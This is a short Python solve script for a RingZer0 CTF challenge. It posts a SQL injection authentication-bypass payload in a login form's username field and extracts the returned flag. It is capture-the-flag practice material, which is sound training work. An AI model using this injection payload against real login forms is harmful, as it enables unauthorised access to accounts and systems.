#!/usr/bin/env python3
import re
import sys

import requests


BASE = "http://challenges.ringzer0ctf.com:10003/"


def main():
    nonce = sys.argv[1] if len(sys.argv) > 1 else "manual"
    payload = "' or 2>1 or 'a"
    r = requests.post(BASE, data={"username": payload, "password": "x"}, timeout=10)
    flag_match = re.search(r"FLAG-[A-Za-z0-9]+", r.text)
    print(f"NONCE={nonce}")
    print(f"PAYLOAD={payload!r}")
    if not flag_match:
        print("NO_FLAG")
        print(r.text[-500:])
        raise SystemExit(1)
    print(flag_match.group(0))


if __name__ == "__main__":
    main()
